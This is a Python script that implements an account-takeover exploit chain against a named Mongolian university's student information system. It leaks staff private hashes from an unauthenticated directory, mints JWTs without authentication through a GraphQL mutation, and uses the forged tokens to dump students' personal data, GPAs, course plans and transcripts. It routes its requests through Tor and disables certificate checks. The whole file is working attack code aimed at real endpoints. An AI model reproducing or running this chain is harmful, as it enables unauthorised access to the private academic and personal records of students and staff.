#!/usr/bin/env python3
"""
SISi ATO Chain Tool — sisi_ato.py
==================================
Easily-craftable, read-only exploits derived from SISi+ APK + prior findings:

  search <name>   zero-auth staff directory → privHash leak
  mint <hash>     unauthenticated JWT mint via access(privateHash)   (CRITICAL-1)
  dump <privHash> forged-token cross-user data dump (PII/GPA/plan/courses/transcripts)
  chain <name>    search → mint → dump (full chain in one shot)

All read-only. Dump works on any privHash (staff or student).
"""
import argparse
import json
import sys
import urllib3
from pathlib import Path

import requests
import ghost

urllib3.disable_warnings()
BASE = Path(__file__).parent
GQL = "https://support3.num.edu.mn/api/hc/graphql"
STUD_API = "https://stud-api.num.edu.mn"
MY = json.loads((BASE / "auth_data.json").read_text()) if (BASE / "auth_data.json").exists() else {}


def post(url, payload, headers=None, params=None):
    return ghost.session().post(url, json=payload, headers=headers or {}, params=params, verify=False, timeout=25)


def search_emp(name):
    r = post(f"{STUD_API}/topMenus/SearchEmpDetails", {}, params={"str": name})
    if r.status_code == 200:
        try:
            return r.json()
        except Exception:
            return []
    return []


def mint(hashval):
    r = post(GQL, {"query": f'mutation {{ access(privateHash: "{hashval}") }}'})
    try:
        return r.json()["data"]["access"]
    except Exception:
        return None


def gql(query, token):
    return post(GQL, {"query": query}, headers={"Content-Type": "application/json", "Authorization": f"Bearer {token}"})


def cmd_search(name):
    emps = search_emp(name)
    if not emps:
        print("[*] no results")
        return
    print(f"[*] {len(emps)} staff found (zero-auth):")
    for e in emps[:20]:
        print(f"    {e.get('fullName','?'):24s} privHash={e.get('privHash')}  pubHash={e.get('pubHash')}")


def cmd_mint(hashval):
    jwt = mint(hashval)
    print(f"[mint] {hashval}")
    print(f"  JWT: {jwt[:60]}..." if jwt else "  FAILED")


def cmd_dump(hashval, want_gpa=False, want_plan=False, want_courses=False, want_transcripts=False, sid=None):
    jwt = mint(hashval)
    if not jwt:
        print("[!] mint failed")
        return
    print(f"[*] forged token → dumping sih={hashval}")
    h = {"Content-Type": "application/json", "Authorization": f"Bearer {jwt}"}

    def q(label, query):
        r = post(GQL, {"query": query}, headers=h)
        print(f"--- {label} ---")
        try:
            d = r.json().get("data", {})
            print(json.dumps(d, ensure_ascii=False)[:900])
        except Exception:
            print(r.text[:300])

    q("student (PII)", f'{{ student(sih: "{hashval}") {{ sid privateHash publicHash cardNr lname fname fnamem lnamem }} }}')
    if want_gpa:
        q("GPA", f'{{ studentGPA(sih: "{hashval}", pid: 0) {{ gpa gpaFinal totalCred }} }}')
    if want_plan:
        q("plan semesters", f'{{ studentPlanSemesters(sih: "{hashval}", curid: 0) {{ year sems {{ semid semname }} }} }}')
    if want_courses:
        q("group courses", f'{{ studentGroupCourses(sih: "{hashval}", curid: 0, groupid: 1) {{ courseId credit subjectm }} }}')
    if want_transcripts:
        s = sid or ""
        q("final transcripts", f'{{ studentFinalTranscripts(sid: {s}, curid: 0) {{ courseID credit result_Word mainWord }} }}')


def cmd_chain(name):
    print(f"[1] search '{name}' (zero-auth)...")
    emps = search_emp(name)
    if not emps:
        print("    none")
        return
    e = emps[0]
    print(f"    target: {e.get('fullName')} privHash={e['privHash']}")
    print("[2] minting JWT...")
    jwt = mint(e["privHash"])
    if not jwt:
        print("    mint failed"); return
    print(f"    JWT: {jwt[:50]}...")
    victim = MY.get("sih", "")
    print(f"[3] dumping victim student sih={victim} with forged staff token...")
    cmd_dump(victim)


def main():
    ghost.activate("tor")
    print("👻 whoami:", ghost.whoami())
    ap = argparse.ArgumentParser(description="SISi ATO chain tool (read-only)")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p1 = sub.add_parser("search", help="zero-auth staff privHash search")
    p1.add_argument("name")
    p2 = sub.add_parser("mint", help="mint JWT for a privHash")
    p2.add_argument("hash")
    p3 = sub.add_parser("dump", help="dump data for a privHash via forged token")
    p3.add_argument("hash")
    p3.add_argument("--gpa", action="store_true")
    p3.add_argument("--plan", action="store_true")
    p3.add_argument("--courses", action="store_true")
    p3.add_argument("--transcripts", action="store_true")
    p3.add_argument("--sid", help="numeric sid for transcripts")
    p4 = sub.add_parser("chain", help="search → mint → dump")
    p4.add_argument("name")
    a = ap.parse_args()

    if a.cmd == "search":
        cmd_search(a.name)
    elif a.cmd == "mint":
        cmd_mint(a.hash)
    elif a.cmd == "dump":
        cmd_dump(a.hash, a.gpa, a.plan, a.courses, a.transcripts, a.sid)
    elif a.cmd == "chain":
        cmd_chain(a.name)


if __name__ == "__main__":
    main()
